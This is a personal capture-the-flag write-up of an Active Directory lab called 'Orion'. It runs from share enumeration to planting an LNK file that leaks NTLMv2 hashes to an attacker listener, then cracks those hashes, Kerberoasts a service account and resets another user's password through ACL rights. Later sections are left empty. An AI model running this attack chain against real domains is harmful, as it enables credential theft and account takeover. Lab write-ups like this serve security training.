# Attacktive Directory
- Platform:  HACKSMARTER
- Link: https://www.hacksmarter.org/courses/f45b3f86-5535-41c1-8f39-eb728b54132f/take/orion
- OS: 
- Tags: AD

Disclaimer: This writeup is for my personal learning record only. Please kindly forgive any mistaken content. If there is any infringement, please contact me immediately and I will remove it.



### Preview
![](assets/Pasted%20image%2020261230115155.png)


DOMAIN=orion.local
IP=10.0.0.5
USER=
PASS=
## Enumeration 

### Nmap for the IT Workstation

```
nmap -p135,139,445,3389 -sCV  -Pn  -sT  $IP -T4 --min-rate 4000
Starting Nmap 7.99 ( https://nmap.org ) at 2026-12-30 13:01 +0800
Nmap scan report for 10.0.0.6
Host is up (0.38s latency).

PORT     STATE SERVICE       VERSION
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp  open  microsoft-ds?
3389/tcp open  ms-wbt-server
|_ssl-date: TLS randomness does not represent time
| rdp-ntlm-info: 
|   Target_Name: ORION
|   NetBIOS_Domain_Name: ORION
|   NetBIOS_Computer_Name: WS-IT
|   DNS_Domain_Name: orion.local
|   DNS_Computer_Name: WS-IT.orion.local
|   DNS_Tree_Name: orion.local
|   Product_Version: 10.0.26100
|_  System_Time: 2026-12-30T05:01:57+00:00
| ssl-cert: Subject: commonName=WS-IT.orion.local
| Not valid before: 2026-10-02T15:45:35
|_Not valid after:  2027-04-03T15:45:35
1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :
SF-Port3389-TCP:V=7.99%I=7%D=12/30%Time=6B349035%P=aarch64-unknown-linux-g
SF:nu%r(TerminalServerCookie,13,"\x03\0\0\x13\x0e\xd0\0\0\x124\0\x02\?\x08
SF:\0\x02\0\0\0");
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
|_nbstat: NetBIOS name: WS-IT, NetBIOS user: <unknown>, NetBIOS MAC: 12:ff:c6:c8:ce:01 (unknown)
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled and required
| smb2-time: 
|   date: 2026-12-30T05:01:57
|_  start_date: N/A

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 71.47 seconds


```

### SMBMAP

```
smbmap -H $IP -u 'guest'

    ________  ___      ___  _______   ___      ___       __         _______
   /"       )|"  \    /"  ||   _  "\ |"  \    /"  |     /""\       |   __ "\
  (:   \___/  \   \  //   |(. |_)  :) \   \  //   |    /    \      (. |__) :)
   \___  \    /\  \/.    ||:     \/   /\   \/.    |   /' /\  \     |:  ____/
    __/  \   |: \.        |(|  _  \  |: \.        |  //  __'  \    (|  /
   /" \   :) |.  \    /:  ||: |_)  :)|.  \    /:  | /   /  \   \  /|__/ \
  (_______/  |___|\__/|___|(_______/ |___|\__/|___|(___/    \___)(_______)
-----------------------------------------------------------------------------
SMBMap - Samba Share Enumerator v1.10.7 | Shawn Evans - ShawnDEvans@gmail.com
                     https://github.com/ShawnDEvans/smbmap

[*] Detected 1 hosts serving SMB                                                                                                  
[*] Established 1 SMB connections(s) and 1 authenticated session(s)                                                          
                                                                                                                             
[+] IP: 10.0.0.6:445    Name: 10.0.0.6                  Status: Authenticated
        Disk                                                    Permissions     Comment
        ----                                                    -----------     -------
        ADMIN$                                                  NO ACCESS       Remote Admin
        C$                                                      NO ACCESS       Default share
        Company                                                 NO ACCESS       Company documents - all staff
        x                                                    READ ONLY       Remote IPC
        IT                                                      NO ACCESS       IT admins only
        Uploads                                                 READ, WRITE     Public Upload Share
[*] Closed 1 connections                                                                                  

```

##### Nothing in  IPC$

#### Get some information from the Uploads share file

```
 get README.txt -
Orion Corp - Public Upload Share
=================================

This share is provided for staff to drop files for the IT department
(scanned documents, logs, screenshots, driver files, etc.).

GUIDELINES
----------
- Files placed here are collected and processed by IT daily.
- Do NOT store sensitive or personal data in this folder.
- Files older than 30 days are automatically removed.
- For urgent requests, contact the helpdesk: helpdesk@orion.local

Thank you,
Orion Corp IT Operationsgetting file \README.txt of size 509 as - (0.4 KiloBytes/sec) (average 0.4 KiloBytes/sec)
smb: \> 

```

#### Since it's writable, I am trying to NTML_Theft.py it. I've tried it for a while, but it's doesn't work for me this time. So I try Slinky module. it works.

```
nxc smb $IP -u 'guest' -p '' -M slinky -o SERVER=192.168.211.2 NAME=0xB1rd SHARES=Uploads
/usr/lib/python3/dist-packages/lsassy/impacketfile.py:90: SyntaxWarning: 'return' in a 'finally' block
  return True
SMB         10.0.0.6        445    WS-IT            [*] Windows 11 / Server 2025 Build 26100 x64 (name:WS-IT) (domain:orion.local) (signing:True) (SMBv1:None)                                                                                                                                                          
SMB         10.0.0.6        445    WS-IT            [+] orion.local\guest: 
SMB         10.0.0.6        445    WS-IT            [-] Provided Neo4J credentials (neo4j:bloodhoundcommunityedition) are not valid.
SMB         10.0.0.6        445    WS-IT            [*] Enumerated shares
SMB         10.0.0.6        445    WS-IT            Share           Permissions     Remark
SMB         10.0.0.6        445    WS-IT            -----           -----------     ------
SMB         10.0.0.6        445    WS-IT            ADMIN$                          Remote Admin
SMB         10.0.0.6        445    WS-IT            C$                              Default share
SMB         10.0.0.6        445    WS-IT            Company                         Company documents - all staff
SMB         10.0.0.6        445    WS-IT            IPC$            READ            Remote IPC
SMB         10.0.0.6        445    WS-IT            IT                              IT admins only
SMB         10.0.0.6        445    WS-IT            Uploads         READ,WRITE      Public Upload Share
SLINKY      10.0.0.6        445    WS-IT            [+] Found writable share: Uploads
SLINKY      10.0.0.6        445    WS-IT            [+] Created LNK file on the Uploads share

```

```
ORION\b.williams
[SMB] NTLMv2-SSP Hash     : b.williams::ORION:18a819eb63a1105e:18CAE012F9721C94CDFBDD1663247F32:010100000000000000B269566198DD018D748A5567381A960000000002000800520053004800480001001E00570049004E002D004E00350054003300480044005200320051004700460004003400570049004E002D004E0035005400330048004400520032005100470046002E0052005300480048002E004C004F00430041004C000300140052005300480048002E004C004F00430041004C000500140052005300480048002E004C004F00430041004C000700080000B269566198DD01060004000200000008003000300000000000000000000000002000001C331DA9556B5BBCB2D47AC602BD60EC9EDE25D564F34CEAA55D30DA449EC08D0A001000000000000000000000000000000000000900240063006900660073002F003100390032002E003100360038002E003200310031002E0032000000000000000000 


john hash_ntlm --wordlist=/usr/share/wordlists/rockyou.txt
Using default input encoding: UTF-8
Loaded 1 password hash (netntlmv2, NTLMv2 C/R [MD4 HMAC-MD5 32/64])
Will run 5 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
williams123      (b.williams)     
1g 0:00:00:00 DONE (2026-12-30 13:29) 11.11g/s 3640Kp/s 3640Kc/s 3640KC/s 24782478..01diva
Use the "--show --format=netntlmv2" options to display all of the cracked passwords reliably
Session completed. 

```


DOMAIN=orion.local
IP=10.0.0.5
USER=b.williams
PASS=williams123

#### BloodHound and search for As-rep and Kerbroasting

```
impacket-GetUserSPNs $DOMAIN/$USER:"$PASS" -dc-ip $IP -request > kerberoast.txt



cat kerb.txt      
$krb5tgs$23$*svc-onboarding$ORION.LOCAL$orion.local/svc-onboarding*$8b93a78b8f46e7143d5bdab51a86013d$c8167bedb5f8afa9481b7c5ac47f49609bd7d6a4d01119e98d799b2d8659f7dbf7326fd3d57abc666dfb45a448aafc058917a10b184e41b61eb48f3da1d5bbdf59854af3e67b2aaf40a997ea6b40515d808d4d5fc024abe158dfaef5ccd4773c77daf5ae4dae1f3279ea205b6c277499e03bb1b31f9b94db73d1098dab696bb25968b731651b1728d57a5f8b67c5ae2d1e25ceeb87257f3de82f7d00edc74d7b5b9b2a28a8d9ae6757b901d27dcf9549ca5195403a2fbfba5dfd80a5b8b4627b4b2908493d0f4988b045cf669172c0778e5e0ff000ba958aff2dcd67b8de3f06ead5ef8b34d4ddb1dbd3e576dbb04a2fd1e34538a21ec64fc0104da5136b1e55cabb252eb468095eecfb3a6147766bfb8bbca4fce3fe9fbfabcaf9ec5ec5e32b10dbf1a75f1de3660a9474c2c6d208df0128bc218a0ffdd6a70880b6bf980f0663e83a16bbf162deea669f59ae3a7fe7e134d51639553f55ed33ca8594f13ffc01ba5ca9284ebd1bae9777f05fe5d60ec999c337da177ab409c08f53d8f7c044ffa1b7d8755cb2e3524237d3d323886e553499ae0f423057aa8067e2212449908b733a194747e2e1e056dd708d25205e245745159e804c4f4b5cc8827956ce5cd08e19213180b2ed990de1aae446efed966214b0387fb87eeb52ee42c00536ca8c4e5e7853b428366fdba88b68f451a00aef9b91445430da670a7712fe6343a8bf678b37266b9cd79f3d771c355bb302c03b212d64a9a4465eaa1010f4c27f4ae5b41ed6ac3337d5ce3aacfdc59b15e2820e43ae58ec9ea35d70607ea2d3a7bf16060e2f3db5d833f8e5f476d7a839cb2bc518f9c740e249ec3e2657df67cb18281be0b8c7a585a89e927765264ca8ba546b5fe1d35d5ee7aa7642af6ae5178843c0d8a2becdeadb8ec6ab7c4a17404441d591ba8fc0ff2a9c8932a94171974cf619652dbd0033d0da595587f6cab5c9cc2c3aacd478ccec4ae0a78a314551a79516c21024e8c92ffc715472249f9e0831e47813197592c80ebf3b67e60c7fe8e59abcf3a525e5a8fb4a2ece1d918064fa8833a1f803dab10cd9fa3fc408097418dbbbfcb42da95ab6d124896aab8d8932c0da900813afd342862e407490f6a5ca1c611598f9c2f0c41cda0cf1d5e70779a912a32f5af4b67dd77d522ad85a3a2cfa86512f08a22132f91aa89591dd733f1dafa3ac8975c8d2c60e2b8927a7eb21df17202831a11cc2c4efb39775466ee18304a6fe02611a8d4b4450c2b40e7ee56ef4eff51daa3e78885badd9ff6084e8db69577560d5c267cda2b14ea6109d079a4af4417b781e8e0c90f0a048c13e0f6e6bc66657bb51174cf81f43b63f632a90d255afbcade768a3c488a835527d1721a4847a704af0ac13e482c54d68c69eb3b304983ce06dfa200f7bbbb704402c62ef52b871389420bdbade6221b5210ff80edf437d116b7c8184443e5f06e2c5c0642b7717
                                                                                                               
```


### Crack the kerb

```
john kerb.txt --wordlist=/usr/share/wordlists/rockyou.txt 
Using default input encoding: UTF-8
Loaded 1 password hash (krb5tgs, Kerberos 5 TGS etype 23 [MD4 HMAC-MD5 RC4])
Will run 5 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
password2510     (?)     
1g 0:00:00:00 DONE (2026-12-30 14:09) 2.564g/s 3780Kp/s 3780Kc/s 3780KC/s pink918..mosneag
Use the "--show" option to display all of the cracked passwords reliably
Session completed. 

```

```
DOMAIN=orion.local
IP=10.0.0.5
USER=svc-onboarding
PASS=password2510
```


### The privilege from svc-onboarding 

![](assets/Pasted%20image%2020261230141056.png)

![](assets/Pasted%20image%2020261230141305.png)

##### We are from User svc-onboarding . it seems we can exploit the 3 acounts. But only the S.mitchell got outbound right. And  s.mitchell can exploit two accounts. But only the D.miller caught my interest, becasue it got the Remote right. So the attack route should be:


```
svc-onboarding -> s.mitchell -> d.miller
```

#### Change s.mitchell password

```
nxc smb "$IP" -u "$USER" -p "$PASS" -M change-password -o USER="$TUSER" NEWPASS=NewPass123!
/usr/lib/python3/dist-packages/lsassy/impacketfile.py:90: SyntaxWarning: 'return' in a 'finally' block
  return True
SMB         10.0.0.5        445    DC01             [*] Windows 11 / Server 2025 Build 26100 x64 (name:DC01) (domain:orion.local) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.0.0.5        445    DC01             [+] orion.local\svc-onboarding:password2510 
SMB         10.0.0.5        445    DC01             [-] Provided Neo4J credentials (neo4j:bloodhoundcommunityedition) are not valid.
CHANGE-P... 10.0.0.5        445    DC01             [+] Successfully changed password for s.mitchell

```

```
DOMAIN=orion.local
IP=10.0.0.5
USER=s.mitchell
PASS=NewPass123!
```


#### 



## Initial Access 

## Post Exploitation 
## Privilege Escalation 

## Flags  

**Try youself**
## Takeaway 


## References